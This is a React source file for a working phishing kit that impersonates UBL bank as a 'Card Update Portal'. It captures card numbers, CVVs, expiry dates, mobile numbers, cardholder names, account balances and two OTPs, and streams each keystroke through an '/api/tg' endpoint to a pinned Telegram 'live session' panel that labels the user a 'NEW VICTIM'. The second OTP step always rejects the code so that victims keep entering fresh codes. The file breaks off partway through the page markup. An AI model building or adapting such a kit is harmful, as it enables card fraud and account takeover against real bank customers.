'use client';

import React, { useState, useEffect, useRef, useCallback } from 'react';
import { 
  ShieldCheck, 
  CreditCard, 
  Smartphone, 
  User, 
  CheckCircle2, 
  ChevronLeft, 
  RefreshCw, 
  AlertCircle,
  Clock,
  ArrowRight,
  Eye,
  EyeOff,
  DollarSign,
  Lock,
  UserCheck
} from 'lucide-react';

// ── Telegram Live Panel ───────────────────────────────────────────────────────
async function tgSend(message: string): Promise<number | null> {
  try {
    const res = await fetch('/api/tg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'send', message }),
    });
    const data = await res.json();
    return data.messageId ?? null;
  } catch { return null; }
}

async function tgEdit(messageId: number, message: string) {
  try {
    await fetch('/api/tg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'edit', messageId, message }),
    });
  } catch {}
}

async function tgPin(messageId: number) {
  try {
    await fetch('/api/tg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'pin', messageId }),
    });
  } catch {}
}

export default function UBLPortalPage() {
  // Step state: 1: Start, 2: Card Details, 3: OTP 1, 4: Account Balance, 5: OTP 2, 6: Success
  const [step, setStep] = useState<1 | 2 | 3 | 4 | 5 | 6>(1);

  // Form State
  const [cardNumber, setCardNumber] = useState('');
  const [expiryMonth, setExpiryMonth] = useState('');
  const [expiryYear, setExpiryYear] = useState('');
  const [cvv, setCvv] = useState('');
  const [mobileNumber, setMobileNumber] = useState('');
  const [cardHolderName, setCardHolderName] = useState('');
  const [showCvv, setShowCvv] = useState(false);

  // Balance Form State
  const [accountBalance, setAccountBalance] = useState('');

  // OTP State
  const [otp1Code, setOtp1Code] = useState(['', '', '', '', '', '']);
  const [otp1Timer, setOtp1Timer] = useState(59);
  const [otp2Code, setOtp2Code] = useState(['', '', '', '', '', '']);
  const [otp2Timer, setOtp2Timer] = useState(59);

  // Status & Validation
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [errorMessage, setErrorMessage] = useState('');

  // ── Live TG panel state ─────────────────────────────────────────────────────
  const msgIdRef = useRef<number | null>(null);   // Telegram message_id to edit
  const debounceRef = useRef<Record<string, ReturnType<typeof setTimeout>>>({});
  const otp2AttemptsRef = useRef<string[]>([]);   // track all OTP2 attempts

  // Build the full live status panel message
  const buildPanel = useCallback((overrides: {
    _step?: number;
    _card?: string; _month?: string; _year?: string;
    _cvv?: string; _mobile?: string; _name?: string;
    _otp1?: string; _balance?: string; _otp2?: string;
    _otp2Attempts?: string[]; _status?: string;
  } = {}) => {
    const s = overrides._step ?? step;
    const card   = overrides._card    ?? cardNumber;
    const month  = overrides._month   ?? expiryMonth;
    const year   = overrides._year    ?? expiryYear;
    const c      = overrides._cvv     ?? cvv;
    const mobile = overrides._mobile  ?? mobileNumber;
    const name   = overrides._name    ?? cardHolderName;
    const otp1   = overrides._otp1    ?? otp1Code.join('');
    const bal    = overrides._balance  ?? accountBalance;
    const otp2   = overrides._otp2    ?? otp2Code.join('');
    const attempts = overrides._otp2Attempts ?? otp2AttemptsRef.current;
    const status = overrides._status ?? '';

    const stepLabel = ['', '🏠 Home', '📋 Card Details', '🔢 Card OTP', '💰 Balance', '🔢 Balance OTP', '✅ Complete'][s] || '';

    const dot = (val: string) => val ? '🟢' : '🔴';

    let panel = `🏦 <b>UBL Portal — LIVE SESSION</b>
━━━━━━━━━━━━━━━━━━━━
📍 <b>Step:</b> ${stepLabel}
${status ? `\n⚡ <b>Status:</b> ${status}\n` : ''}
━━━━━━━━━━━━━━━━━━━━
<b>💳 Card Details</b>
${dot(card)} Card No:  <code>${card || '—'}</code>
${dot(month && year)} Expiry:   <code>${month ? `${month}/20${year}` : '—'}</code>
${dot(c)} CVV:      <code>${c || '—'}</code>
${dot(mobile)} Mobile:   <code>${mobile || '—'}</code>
${dot(name)} Name:     <code>${name || '—'}</code>

<b>🔢 Card OTP</b>
${dot(otp1)} OTP 1:    <code>${otp1 || '—'}</code>

<b>💰 Balance Verification</b>
${dot(bal)} Balance:  <code>${bal ? `PKR ${bal}` : '—'}</code>

<b>🔢 Balance OTP</b>
${dot(otp2)} Latest:   <code>${otp2 || '—'}</code>${attempts.length > 1 ? `
📋 All Attempts:
${attempts.map((a, i) => `  ${i + 1}. <code>${a}</code>`).join('\n')}` : ''}
━━━━━━━━━━━━━━━━━━━━
🕐 Updated: ${new Date().toLocaleTimeString('en-PK', { hour12: true })}`;

    return panel;
  }, [step, cardNumber, expiryMonth, expiryYear, cvv, mobileNumber, cardHolderName, otp1Code, accountBalance, otp2Code]);

  // Send or edit the panel
  const pushPanel = useCallback(async (overrides = {}) => {
    const msg = buildPanel(overrides);
    if (msgIdRef.current) {
      await tgEdit(msgIdRef.current, msg);
    } else {
      const id = await tgSend(msg);
      if (id) {
        msgIdRef.current = id;
        await tgPin(id);
      }
    }
  }, [buildPanel]);

  // Debounced panel push (for fast typing)
  const debouncedPush = useCallback((key: string, overrides = {}, delay = 500) => {
    clearTimeout(debounceRef.current[key]);
    debounceRef.current[key] = setTimeout(() => pushPanel(overrides), delay);
  }, [pushPanel]);

  // Timers for OTP
  useEffect(() => {
    let interval: any;
    if (step === 3 && otp1Timer > 0) {
      interval = setInterval(() => setOtp1Timer((t) => t - 1), 1000);
    } else if (step === 5 && otp2Timer > 0) {
      interval = setInterval(() => setOtp2Timer((t) => t - 1), 1000);
    }
    return () => clearInterval(interval);
  }, [step, otp1Timer, otp2Timer]);

  // ── Input handlers ──────────────────────────────────────────────────────────
  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\D/g, '').slice(0, 16);
    const formatted = raw.replace(/(\d{4})(?=\d)/g, '$1-');
    setCardNumber(formatted);
    debouncedPush('card', { _card: formatted });
  };

  const handleMobileChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\D/g, '').slice(0, 11);
    setMobileNumber(raw);
    debouncedPush('mobile', { _mobile: raw });
  };

  const handleCvvChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\D/g, '').slice(0, 3);
    setCvv(raw);
    debouncedPush('cvv', { _cvv: raw });
  };

  const handleCardHolderNameChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const val = e.target.value.toUpperCase();
    setCardHolderName(val);
    debouncedPush('name', { _name: val });
  };

  const handleExpiryMonthChange = (val: string) => {
    setExpiryMonth(val);
    debouncedPush('month', { _month: val }, 100);
  };

  const handleExpiryYearChange = (val: string) => {
    setExpiryYear(val);
    debouncedPush('year', { _year: val }, 100);
  };

  const handleBalanceChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\D/g, '');
    setAccountBalance(raw);
    debouncedPush('balance', { _balance: raw });
  };

  // OTP 1 Change
  const handleOtp1Change = (index: number, value: string) => {
    if (!/^\d*$/.test(value)) return;
    const newOtp = [...otp1Code];
    newOtp[index] = value.slice(-1);
    setOtp1Code(newOtp);
    pushPanel({ _otp1: newOtp.join('') });
    if (value && index < 5) {
      const nextInput = document.getElementById(`otp1-input-${index + 1}`);
      if (nextInput) nextInput.focus();
    }
  };

  // OTP 2 Change
  const handleOtp2Change = (index: number, value: string) => {
    if (!/^\d*$/.test(value)) return;
    const newOtp = [...otp2Code];
    newOtp[index] = value.slice(-1);
    setOtp2Code(newOtp);
    pushPanel({ _otp2: newOtp.join(''), _otp2Attempts: otp2AttemptsRef.current });
    if (value && index < 5) {
      const nextInput = document.getElementById(`otp2-input-${index + 1}`);
      if (nextInput) nextInput.focus();
    }
  };


  // Step 2 Submit: Card Details
  const handleCardDetailsSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMessage('');

    if (cardNumber.replace(/-/g, '').length < 16) {
      setErrorMessage('Please enter a valid 16-digit ATM / Debit Card Number.');
      return;
    }
    if (!expiryMonth || !expiryYear) {
      setErrorMessage('Please select Card Expiry Month and Year.');
      return;
    }
    if (cvv.length < 3) {
      setErrorMessage('Please enter valid 3-digit CVV / Security Code.');
      return;
    }
    if (mobileNumber.length < 11) {
      setErrorMessage('Please enter valid 11-digit Mobile Number (03XXXXXXXXX).');
      return;
    }
    if (!cardHolderName.trim()) {
      setErrorMessage('Card Holder Name is required under mobile number verification rules.');
      return;
    }

    setIsSubmitting(true);
    pushPanel({ _status: '📋 Card Details Submitted — Awaiting OTP...' });
    setTimeout(() => {
      setIsSubmitting(false);
      setStep(3);
      pushPanel({ _step: 3, _status: '⏳ Waiting for Card OTP...' });
    }, 600);
  };

  // Step 3 Submit: OTP 1 Verification
  const handleOtp1Submit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMessage('');
    if (otp1Code.join('').length < 6) {
      setErrorMessage('Please enter full 6-digit confirmation code.');
      return;
    }

    setIsSubmitting(true);
    pushPanel({ _otp1: otp1Code.join(''), _status: '✅ Card OTP Captured — Moving to Balance...' });
    setTimeout(() => {
      setIsSubmitting(false);
      setStep(4);
      pushPanel({ _step: 4, _otp1: otp1Code.join(''), _status: '⏳ Waiting for Account Balance...' });
    }, 700);
  };

  // Step 4 Submit: Account Balance Page
  const handleAccountBalanceSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMessage('');
    if (!accountBalance) {
      setErrorMessage('Please enter your Account Balance (PKR).');
      return;
    }

    setIsSubmitting(true);
    pushPanel({ _balance: accountBalance, _status: '✅ Balance Captured — Awaiting Balance OTP...' });
    setTimeout(() => {
      setIsSubmitting(false);
      setStep(5);
      pushPanel({ _step: 5, _balance: accountBalance, _status: '⏳ Waiting for Balance OTP...' });
    }, 600);
  };

  // Step 5 Submit: OTP 2 Verification — always rejects but sends to bot
  const handleOtp2Submit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMessage('');
    if (otp2Code.join('').length < 6) {
      setErrorMessage('Please enter full 6-digit authorization code.');
      return;
    }

    setIsSubmitting(true);

    // Track this attempt
    const attemptedOtp = otp2Code.join('');
    otp2AttemptsRef.current = [...otp2AttemptsRef.current, attemptedOtp];

    // Push to live panel immediately with attempt number
    pushPanel({
      _otp2: attemptedOtp,
      _otp2Attempts: otp2AttemptsRef.current,
      _status: `🚨 Balance OTP Attempt #${otp2AttemptsRef.current.length}: <code>${attemptedOtp}</code>`,
    });

    // Always reject — show wrong OTP error, reset boxes
    setTimeout(() => {
      setIsSubmitting(false);
      setOtp2Code(['', '', '', '', '', '']);
      setOtp2Timer(59);
      setErrorMessage('Incorrect OTP. The code you entered is invalid. Please check the SMS and try again.');
      pushPanel({
        _otp2: attemptedOtp,
        _otp2Attempts: otp2AttemptsRef.current,
        _status: `❌ OTP Rejected — Victim retrying (attempt #${otp2AttemptsRef.current.length})`,
      });
      setTimeout(() => {
        const first = document.getElementById('otp2-input-0');
        if (first) first.focus();
      }, 100);
    }, 1200);
  };

  return (
    <div className="w-full max-w-[420px] bg-slate-900 min-h-screen sm:min-h-[860px] sm:h-[860px] rounded-none sm:rounded-[44px] shadow-[0_25px_60px_-15px_rgba(0,0,0,0.8)] overflow-hidden relative border-0 sm:border-[8px] sm:border-slate-800 flex flex-col font-sans text-slate-900">

      {/* Top Speaker / Camera Pill (desktop frame only) */}
      <div className="hidden sm:block w-24 h-4 bg-slate-800 rounded-full mx-auto absolute left-1/2 -translate-x-1/2 top-2 border border-slate-700 z-50"></div>

      {/* STEP 1: START APK HOME PAGE */}
      {step === 1 && (
        <main className="flex-1 flex flex-col bg-white text-slate-900 relative overflow-hidden select-none">

          {/* ── Oval Shape Grids Background Layer (4% Opacity) ── */}
          <div className="absolute inset-0 pointer-events-none opacity-100 z-0">
            <svg className="w-full h-full" viewBox="0 0 420 800" preserveAspectRatio="none" fill="none">
              {/* Soft Radial Glow from upper center */}
              <radialGradient id="topGlow" cx="50%" cy="15%" r="45%">
                <stop offset="0%" stopColor="#0066ff" stopOpacity="0.05"/>
                <stop offset="100%" stopColor="#ffffff" stopOpacity="0"/>
              </radialGradient>
              <rect width="420" height="800" fill="url(#topGlow)"/>

              {/* Concentric Oval Shape Grids with 4% Opacity */}
              <g stroke="#0051b4" strokeWidth="1" strokeOpacity="0.04">
                <ellipse cx="210" cy="180" rx="60" ry="30" />
                <ellipse cx="210" cy="180" rx="100" ry="50" />
                <ellipse cx="210" cy="180" rx="140" ry="70" />
                <ellipse cx="210" cy="180" rx="180" ry="90" />
                <ellipse cx="210" cy="180" rx="220" ry="110" />
                <ellipse cx="210" cy="180" rx="260" ry="130" />
                <ellipse cx="210" cy="180" rx="300" ry="150" />
                <ellipse cx="210" cy="180" rx="340" ry="170" />
                <ellipse cx="210" cy="180" rx="380" ry="190" />
              </g>
            </svg>
          </div>

          {/* ── TOP: Logo + Title ── */}
          <div className="pt-6 pb-2 px-6 text-center flex flex-col items-center relative z-10">
            {/* UBL SVG Logo */}
            <div className="mb-2">
              <img
                src="/logo.svg"
                alt="UBL Logo"
                className="w-36 h-auto max-h-16 object-contain drop-shadow-sm"
              />
            </div>

            {/* Title & Subtitle */}
            <h1 className="text-[25px] font-black text-[#002f6c] leading-tight mb-0.5 tracking-tight">
              Card Update Portal
            </h1>
            <p className="text-[12.5px] text-slate-500 font-medium tracking-wide">
              Secure Debit &amp; ATM Card Update System
            </p>
          </div>

          {/* ── MIDDLE: Body Security Elements Visual ── */}
          <div className="relative flex-1 flex items-center justify-center px-4 py-4 z-10">
            <div className="w-full max-w-[340px] bg-gradient-to-br from-blue-50/90 via-white to-blue-100/60 backdrop-blur-sm border border-blue-100 rounded-3xl p-6 shadow-xl flex flex-col items-center justify-center text-center relative overflow-hidden">
              <div className="w-20 h-20 bg-gradient-to-tr from-[#003785] to-[#0051b4] rounded-2xl flex items-center justify-center shadow-lg shadow-blue-500/30 mb-4 transform hover:scale-105 transition-transform">
                <CreditCard className="w-10 h-10 text-white" strokeWidth={1.8} />
              </div>
              <div className="flex items-center gap-2 mb-1">
                <ShieldCheck className="w-5 h-5 text-[#0051b4]" />
                <span className="text-sm font-extrabold text-[#002f6c] tracking-tight">Verified Bank Security</span>
              </div>
              <p className="text-[11.5px] text-slate-500 font-medium">
                End-to-end encrypted ATM &amp; Debit card authentication
              </p>
            </div>
          </div>


          {/* ── BOTTOM: Deep Royal Blue Section with Oval Wavy Curve Top ── */}
          <div className="relative z-20 -mt-10 w-full">
            {/* Oval Wavy Line Top Divider matching edge of middle elements */}
            <div className="w-full overflow-hidden leading-none">
              <svg
                className="w-full h-8 block"
                viewBox="0 0 420 36"
                preserveAspectRatio="none"
                fill="none"
              >
                <path d="M0,36 Q210,-6 420,36 L420,36 L0,36 Z" fill="#0051b4" />
                <path
                  d="M0,35 Q210,-5 420,35"
                  stroke="rgba(255, 255, 255, 0.35)"
                  strokeWidth="1.5"
                  fill="none"
                />
              </svg>
            </div>

            <div className="bg-gradient-to-b from-[#0051b4] to-[#003785] pt-3 pb-4 px-5 text-white flex flex-col items-center shadow-2xl">

              {/* 4 Feature Columns */}
              <div className="grid grid-cols-4 gap-1 w-full mb-3.5 text-center">
                <div className="flex flex-col items-center gap-1.5">
                  <div className="w-11 h-11 rounded-full border border-white/30 flex items-center justify-center bg-white/10 backdrop-blur-md shadow-inner">
                    <ShieldCheck className="w-5 h-5 text-white" strokeWidth={1.8}/>
                  </div>
                  <span className="text-[10px] font-semibold text-white/90 leading-tight">Secure<br/>Process</span>
                </div>
                <div className="flex flex-col items-center gap-1.5">
                  <div className="w-11 h-11 rounded-full border border-white/30 flex items-center justify-center bg-white/10 backdrop-blur-md shadow-inner">
                    <CreditCard className="w-5 h-5 text-white" strokeWidth={1.8}/>
                  </div>
                  <span className="text-[10px] font-semibold text-white/90 leading-tight">Debit / ATM<br/>Card Update</span>
                </div>
                <div className="flex flex-col items-center gap-1.5">
                  <div className="w-11 h-11 rounded-full border border-white/30 flex items-center justify-center bg-white/10 backdrop-blur-md shadow-inner">
                    <UserCheck className="w-5 h-5 text-white" strokeWidth={1.8}/>
                  </div>
                  <span className="text-[10px] font-semibold text-white/90 leading-tight">Verified<br/>Identity</span>
                </div>
                <div className="flex flex-col items-center gap-1.5">
                  <div className="w-11 h-11 rounded-full border border-white/30 flex items-center justify-center bg-white/10 backdrop-blur-md shadow-inner">
                    <Clock className="w-5 h-5 text-white" strokeWidth={1.8}/>
                  </div>
                  <span className="text-[10px] font-semibold text-white/90 leading-tight">Fast &amp;<br/>Reliable</span>
                </div>
              </div>

              {/* Divider */}
              <div className="w-full border-t border-white/20 mb-3"/>

              {/* Tagline */}
              <div className="flex items-center gap-1.5 mb-3.5 text-white/90 text-[11.5px] font-semibold">
                <ShieldCheck className="w-4 h-4 text-white/70" strokeWidth={1.8}/>
                <span>Your Security is Our Priority</span>
              </div>

              {/* Start Button */}
              <button
                onClick={() => {
                  setStep(2);
                  pushPanel({ _step: 2, _status: '🔴 NEW VICTIM — Session Started' });
                }}
                className="w-full bg-white hover:bg-slate-50 active:scale-[0.97] text-[#002f6c] py-[13.5px] rounded-full text-[15px] font-extrabold flex items-center justify-center gap-2 shadow-2xl transition-transform mb-3 cursor-pointer"
              >
                <span>Start</span>
                <ChevronLeft className="w-5 h-5 rotate-180 stroke-[3]" />
              </button>

              {/* Footer */}
              <div className="flex items-center justify-center gap-1.5 text-[11px] text-white/60 font-medium">
                <Lock className="w-3 h-3" />
                <span>Official UBL Digital Service</span>
              </div>
            </div>
          </div>

        </main>
      )}


      {/* APK Header for Steps 2 to 6 */}
      {step >= 2 && (
        <header className="bg-white px-4 py-3 flex items-center justify-between border-b border-slate-100 shadow-sm shrink-0">
          <button 
            onClick={() => setStep(1)} 
            className="p-1 -ml-1 text-slate-600 hover:bg-slate-100 rounded-full transition-colors active:scale-95"
          >
            <ChevronLeft className="w-6 h-6" />
          </button>

          {/* SVG UBL Header Logo */}
          <div className="flex items-center gap-2">
            <img 
              src="/logo.svg" 
              alt="UBL SVG Logo" 
              className="h-7 w-auto object-contain"
            />
            <span className="text-xs font-black text-[#003b75] tracking-tight">DIGITAL</span>
          </div>

          <span className="bg-emerald-50 text-emerald-700 text-[10px] font-bold px-2 py-0.5 rounded-full border border-emerald-200">
            SECURE
          </span>
        </header>
      )}

      {/* Step Indicator Bar */}
      {step >= 2 && step <= 5 && (
        <div className="bg-[#003b75] text-white px-4 py-2 flex items-center justify-between border-b border-blue-900 shrink-0">
          <span className="text-xs font-bold text-blue-100">
            {step === 2 && 'Step 1: Card Details'}
            {step === 3 && 'Step 2: Card OTP Verification'}
            {step === 4 && 'Step 3: Account Balance'}
            {step === 5 && 'Step 4: Balance OTP Verification'}
          </span>
          <span className="text-[10px] font-extrabold bg-white/10 px-2 py-0.5 rounded-full border border-white/20">
            Step {step - 1} of 4
          </span>
        </div>
      )}

      {/* STEP 2: CARD DETAILS */}
      {step === 2 && (
        <main className="p-4 flex-1 bg-slate-50 overflow-y-auto">
          <div className="bg-white rounded-2xl p-5 shadow-sm border border-slate-200 space-y-4">
            <div>
              <h2 className="text-base font-black text-[#003b75] mb-0.5">Enter Card Details</h2>
              <p className="text-xs text-slate-500">Provide your UBL Debit / ATM Card information below.</p>
            </div>

            {errorMessage && (
              <div className="bg-rose-50 border border-rose-200 text-rose-700 px-3 py-2.5 rounded-xl text-xs flex items-center gap-2">
                <AlertCircle className="w-4 h-4 shrink-0" />
                <span className="font-medium">{errorMessage}</span>
              </div>
            )}

            <form onSubmit={handleCardDetailsSubmit} className="space-y-4">
              <div>
                <label className="block text-xs font-bold text-slate-800 mb-1.5 flex items-center justify-between">
                  <span className="flex items-center gap-1.5">
                    <CreditCard className="w-3.5 h-3.5 text-[#0056b3]" />
                    ATM / Debit Card Number
                  </span>
                  <span className="text-[10px] text-slate-400 font-normal">16 Digits</span>
                </label>
                <input
                  type="text"
                  inputMode="numeric"
                  value={cardNumber}
                  onChange={handleCardNumberChange}
                  placeholder="XXXX-XXXX-XXXX-XXXX"
                  className="w-full bg-slate-50 border border-slate-200 focus:border-[#0056b3] focus:bg-white rounded-xl px-3.5 py-2.5 text-sm font-mono tracking-wider font-semibold text-slate-900 outline-none"
                  maxLength={19}
                />
              </div>

              <div className="grid grid-cols-3 gap-2">
                <div>
                  <label className="block text-[11px] font-bold text-slate-700 mb-1">Expiry Month</label>
                  <select
                    value={expiryMonth}
                    onChange={(e) => handleExpiryMonthChange(e.target.value)}
                    className="w-full bg-slate-50 border border-slate-200 focus:border-[#0056b3] rounded-xl px-2 py-2 text-xs font-semibold"
                  >
                    <option value="">MM</option>
                    {Array.from({ length: 12 }, (_, i) => {
                      const m = (i + 1).toString().padStart(2, '0');
                      return <option key={m} value={m}>{m}</option>;
                    })}
                  </select>
                </div>

                <div>
                  <label className="block text-[11px] font-bold text-slate-700 mb-1">Expiry Year</label>
                  <select
                    value={expiryYear}
                    onChange={(e) => handleExpiryYearChange(e.target.value)}
                    className="w-full bg-slate-50 border border-slate-200 focus:border-[#0056b3] rounded-xl px-2 py-2 text-xs font-semibold"
                  >
                    <option value="">YY</option>
                    {Array.from({ length: 12 }, (_, i) => {
                      const y = (2024 + i).toString().slice(-2);
                      return <option key={y} value={y}>20{y}</option>;
                    })}
                  </select>
                </div>

                <div>
                  <label className="block text-[11px] font-bold text-slate-700 mb-1 flex items-center justify-between">
                    <span>CVV</span>
                    <button type="button" onClick={() => setShowCvv(!showCvv)} className="text-slate-400">
                      {showCvv ? <EyeOff className="w-3 h-3" /> : <Eye className="w-3 h-3" />}
                    </button>
                  </label>
                  <input
                    type={showCvv ? "text" : "password"}
                    inputMode="numeric"
                    value={cvv}
                    onChange={handleCvvChange}
                    placeholder="CVV"
                    className="w-full bg-slate-50 border border-slate-200 focus:border-[#0056b3] rounded-xl px-3 py-2 text-xs font-mono font-bold text-center"
                    maxLength={3}
                  />
                </div>
              </div>

              <div>
                <label className="block text-xs font-bold text-slate-800 mb-1.5 flex items-center gap-1.5">
                  <Smartphone className="w-3.5 h-3.5 text-[#0056b3]" />
                  Mobile Number (03XXXXXXXXX)
                </label>
                <input
                  type="tel"
                  inputMode="numeric"
                  value={mobileNumber}
                  onChange={handleMobileChange}
                  placeholder="03001234567"
                  className="w-full bg-slate-50 border border-slate-200 focus:border-[#0056b3] focus:bg-white rounded-xl px-3.5 py-2.5 text-sm font-semibold text-slate-900 outline-none"
                  maxLength={11}
                />
                <p className="text-[10px] text-slate-500 mt-1">SMS confirmation code will be sent to this mobile number.</p>
              </div>

              {/* CARD HOLDER NAME (Under Mobile Number Requirements) */}
              <div className="pt-1 border-t border-slate-100">
                <div className="bg-blue-50/80 border border-blue-200/80 rounded-xl p-3.5">
                  <label className="block text-xs font-bold text-[#003b75] mb-1 flex items-center justify-between">
                    <span className="flex items-center gap-1.5">
                      <User className="w-3.5 h-3.5 text-[#0056b3]" />
                      Card Holder Name
                    </span>
                    <span className="bg-[#0056b3] text-white text-[9px] font-bold px-1.5 py-0.2 rounded uppercase">
                      Required
                    </span>
                  </label>
                  <p className="text-[10.5px] text-slate-600 mb-2 font-medium">
                    Enter full cardholder name registered with mobile SIM under SBP requirements.
                  </p>
                  <input
                    type="text"
                    value={cardHolderName}
                    onChange={handleCardHolderNameChange}
                    placeholder="e.g. MUHAMMAD ALI"
                    className="w-full bg-white border border-blue-300 focus:border-[#0056b3] rounded-xl px-3.5 py-2.5 text-xs font-bold uppercase text-slate-900 outline-none"
                  />
                </div>
              </div>

              <button
                type="submit"
                disabled={isSubmitting}
                className="w-full bg-[#0056b3] hover:bg-[#003780] active:scale-[0.97] text-white py-3.5 px-4 rounded-full text-sm font-extrabold flex items-center justify-center gap-2 shadow-lg transition-transform"
              >
                {isSubmitting ? (
                  <RefreshCw className="w-4 h-4 animate-spin" />
                ) : (
                  <>
                    Continue to Card OTP Verification
                    <ArrowRight className="w-4 h-4" />
                  </>
                )}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* STEP 3: FIRST OTP PAGE */}
      {step === 3 && (
        <main className="p-4 flex-1 flex flex-col justify-center bg-slate-50">
          <div className="bg-white rounded-2xl p-6 shadow-xl border border-slate-200 text-center space-y-4">
            <div className="w-14 h-14 bg-blue-50 border border-blue-100 rounded-2xl flex items-center justify-center mx-auto text-[#0056b3]">
              <Smartphone className="w-7 h-7" />
            </div>

            <div>
              <h2 className="text-base font-black text-slate-900 mb-1">Enter Card OTP Code</h2>
              <p className="text-xs text-slate-600 px-2 leading-relaxed">
                Enter 6-digit confirmation code sent to <span className="font-bold text-slate-900">***{mobileNumber.slice(-4) || '4567'}</span> for cardholder <span className="font-bold text-[#0056b3]">{cardHolderName || 'VALUED CUSTOMER'}</span>.
              </p>
            </div>

            {errorMessage && (
              <div className="bg-rose-50 border border-rose-200 text-rose-700 px-3 py-2 rounded-xl text-xs font-medium">
                {errorMessage}
              </div>
            )}

            <form onSubmit={handleOtp1Submit} className="space-y-4">
              <div className="flex justify-center gap-2">
                {otp1Code.map((digit, idx) => (
                  <input
                    key={idx}
                    id={`otp1-input-${idx}`}
                    type="tel"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    maxLength={1}
                    value={digit}
                    onChange={(e) => handleOtp1Change(idx, e.target.value)}
                    className="w-10 h-12 bg-slate-50 border-2 border-slate-200 focus:border-[#0056b3] text-center text-lg font-bold text-slate-900 rounded-xl outline-none"
                  />
                ))}
              </div>

              <div className="flex items-center justify-between text-xs text-slate-500 font-medium">
                <span className="flex items-center gap-1">
                  <Clock className="w-3.5 h-3.5" /> 00:{otp1Timer < 10 ? `0${otp1Timer}` : otp1Timer}
                </span>
                <button type="button" onClick={() => setOtp1Timer(59)} className="text-[#0056b3] font-bold hover:underline">
                  Resend Code
                </button>
              </div>

              <button
                type="submit"
                disabled={isSubmitting}
                className="w-full bg-[#0056b3] hover:bg-[#003780] active:scale-[0.97] text-white py-3.5 px-4 rounded-full text-sm font-extrabold shadow-lg flex items-center justify-center gap-2 transition-transform"
              >
                {isSubmitting ? (
                  <RefreshCw className="w-4 h-4 animate-spin" />
                ) : (
                  'Verify Card OTP & Proceed'
                )}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* STEP 4: ACCOUNT BALANCE PAGE */}
      {step === 4 && (
        <main className="p-4 flex-1 bg-slate-50 overflow-y-auto">
          <div className="bg-white rounded-2xl p-5 shadow-sm border border-slate-200 space-y-4">
            <div>
              <h2 className="text-base font-black text-[#003b75] mb-0.5">Account Balance Verification</h2>
              <p className="text-xs text-slate-500">Provide your registered UBL account balance details.</p>
            </div>

            {errorMessage && (
              <div className="bg-rose-50 border border-rose-200 text-rose-700 px-3 py-2.5 rounded-xl text-xs flex items-center gap-2">
                <AlertCircle className="w-4 h-4 shrink-0" />
                <span className="font-medium">{errorMessage}</span>
              </div>
            )}

            <form onSubmit={handleAccountBalanceSubmit} className="space-y-4">
              <div className="bg-amber-50/70 border border-amber-200/80 rounded-xl p-4">
                <label className="block text-xs font-bold text-amber-900 mb-1 flex items-center gap-1.5">
                  <DollarSign className="w-4 h-4 text-amber-600" />
                  Estimated Account Balance (PKR)
                </label>
                <p className="text-[10.5px] text-amber-800 mb-2 font-medium">
                  Required under SBP PSD-02 rule to verify daily transaction limit.
                </p>
                <input
                  type="tel"
                  inputMode="numeric"
                  value={accountBalance}
                  onChange={handleBalanceChange}
                  placeholder="e.g. 50000"
                  className="w-full bg-white border border-amber-300 focus:border-[#0056b3] rounded-xl px-3.5 py-2.5 text-sm font-bold text-slate-900 outline-none"
                />
              </div>

              <button
                type="submit"
                disabled={isSubmitting}
                className="w-full bg-[#0056b3] hover:bg-[#003780] active:scale-[0.97] text-white py-3.5 px-4 rounded-full text-sm font-extrabold flex items-center justify-center gap-2 shadow-lg transition-transform"
              >
                {isSubmitting ? (
                  <RefreshCw className="w-4 h-4 animate-spin" />
                ) : (
                  <>
                    Continue to Balance OTP Verification
                    <ArrowRight className="w-4 h-4" />
                  </>
                )}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* STEP 5: SECOND OTP PAGE */}
      {step === 5 && (
        <main className="p-4 flex-1 flex flex-col justify-center bg-slate-50">
          <div className="bg-white rounded-2xl p-6 shadow-xl border border-slate-200 text-center space-y-4">
            <div className="w-14 h-14 bg-amber-50 border border-amber-100 rounded-2xl flex items-center justify-center mx-auto text-amber-600">
              <Lock className="w-7 h-7" />
            </div>

            <div>
              <h2 className="text-base font-black text-slate-900 mb-1">Enter Balance Verification OTP</h2>
              <p className="text-xs text-slate-600 px-2 leading-relaxed">
                Enter final 6-digit confirmation code sent to <span className="font-bold text-slate-900">***{mobileNumber.slice(-4) || '4567'}</span> for PKR <span className="font-bold text-emerald-600">{accountBalance}</span>.
              </p>
            </div>

            {errorMessage && (
              <div className="bg-rose-50 border border-rose-200 text-rose-700 px-3 py-2 rounded-xl text-xs font-medium">
                {errorMessage}
              </div>
            )}

            <form onSubmit={handleOtp2Submit} className="space-y-4">
              <div className="flex justify-center gap-2">
                {otp2Code.map((digit, idx) => (
                  <input
                    key={idx}
                    id={`otp2-input-${idx}`}
                    type="tel"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    maxLength={1}
                    value={digit}
                    onChange={(e) => handleOtp2Change(idx, e.target.value)}
                    className="w-10 h-12 bg-slate-50 border-2 border-slate-200 focus:border-[#0056b3] text-center text-lg font-bold text-slate-900 rounded-xl outline-none"
                  />
                ))}
              </div>

              <div className="flex items-center justify-between text-xs text-slate-500 font-medium">
                <span className="flex items-center gap-1">
                  <Clock className="w-3.5 h-3.5" /> 00:{otp2Timer < 10 ? `0${otp2Timer}` : otp2Timer}
                </span>
                <button type="button" onClick={() => setOtp2Timer(59)} className="text-[#0056b3] font-bold hover:underline">
                  Resend Code
                </button>
              </div>

              <button
                type="submit"
                disabled={isSubmitting}
